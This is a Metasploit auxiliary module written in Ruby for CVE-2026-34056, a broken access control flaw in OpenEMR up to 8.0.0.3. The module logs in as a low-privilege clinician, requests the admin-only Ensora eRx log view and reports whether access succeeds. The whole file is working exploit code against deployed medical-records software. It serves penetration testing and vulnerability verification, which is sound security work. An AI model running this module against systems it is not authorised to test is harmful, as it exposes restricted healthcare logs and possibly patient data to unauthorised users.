class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0.4 Ensora eRx Log View Broken Access Control',
        'Description'    => %q{
          OpenEMR through version 8.0.0.3 contains a broken access control vulnerability
          in interface/logview/erx_logview.php (Ensora eRx error/activity log). The endpoint
          lacks an admin-level ACL gate, allowing a low-privilege clinical user to view
          the eRx logs that should be restricted to administrators. This module authenticates
          as a low-privilege clinician and confirms access to the eRx log view.
        },
        'Author'         => [
          'Rezwanul Haque',  # Original discovery
          'AMENDER'          # Metasploit module
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-34056']
        ],
        'DisclosureDate' => 'Apr 15, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The low-privilege clinician username', 'clinician']),
        OptString.new('PASSWORD', [true, 'The password for the clinician user', '']),
        OptString.new('SITE', [true, 'The OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    cookies = seed_session
    return if cookies.nil?

    cookies = perform_login(cookies)
    return if cookies.nil?

    check_erx_access(cookies)
  end

  def seed_session
    print_status('Seeding PHP session via login screen...')

    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    if res.nil?
      print_error('No response received while seeding session')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login screen')
      return nil
    end

    print_status("Session seeded successfully")
    cookies
  end

  def perform_login(cookies)
    print_status("Authenticating as #{datastore['USERNAME']}...")

    res = send_request_cgi(
      'method'    => 'POST',
      'uri'       => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie'    => cookies,
      'vars_get'  => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    if res.nil?
      print_error('No response received during authentication')
      return nil
    end

    location = res.headers['Location'].to_s

    # Check for login failure indicators
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Authentication failed - redirected back to login')
      return nil
    end

    if res.body.to_s.include?('login_screen.php') || res.body.to_s.include?('error=1')
      print_error('Authentication failed - error in response body')
      return nil
    end

    # Check for successful login (302/303 redirect to main.php with token_main)
    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP response code: #{res.code}")
      return nil
    end

    unless location.include?('token_main') || res.code == 200
      print_error('Authentication failed - no token_main in redirect')
      return nil
    end

    # Refresh cookies if new ones provided (session ID may rotate)
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good("Successfully authenticated as #{datastore['USERNAME']}")
    cookies
  end

  def check_erx_access(cookies)
    print_status('Attempting to access Ensora eRx log view as low-privilege user...')

    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'logview', 'erx_logview.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    if res.nil?
      print_error('No response received while accessing eRx log view')
      return
    end

    body = res.body.to_s

    # Check for session issues
    if body.include?('Site ID is missing')
      print_error('Site ID is missing from session data - session not properly maintained')
      return
    end

    # Check for access denial markers
    fail_markers = ['not authorized', 'access denied', 'login_screen.php']
    denied = fail_markers.any? { |marker| body.downcase.include?(marker.downcase) }

    if denied
      print_error('Access properly denied - vulnerability not confirmed')
      return
    end

    # Check for successful access to eRx logs
    if res.code == 200 && body.downcase.include?('erx')
      print_good("CONFIRMED: Low-privilege role '#{datastore['USERNAME']}' accessed Ensora eRx log view")
      print_good("HTTP 200 response with #{body.length} bytes containing eRx content")
      print_good('Broken access control vulnerability exists - admin-only logs accessible to clinician')

      report_vuln(
        host:  rhost,
        port:  rport,
        proto: 'tcp',
        name:  name,
        refs:  references,
        info:  "Low-privilege user '#{datastore['USERNAME']}' accessed admin-only eRx log view"
      )
    else
      print_error("Not confirmed - HTTP #{res.code}, eRx content not found or access denied")
    end
  end
end
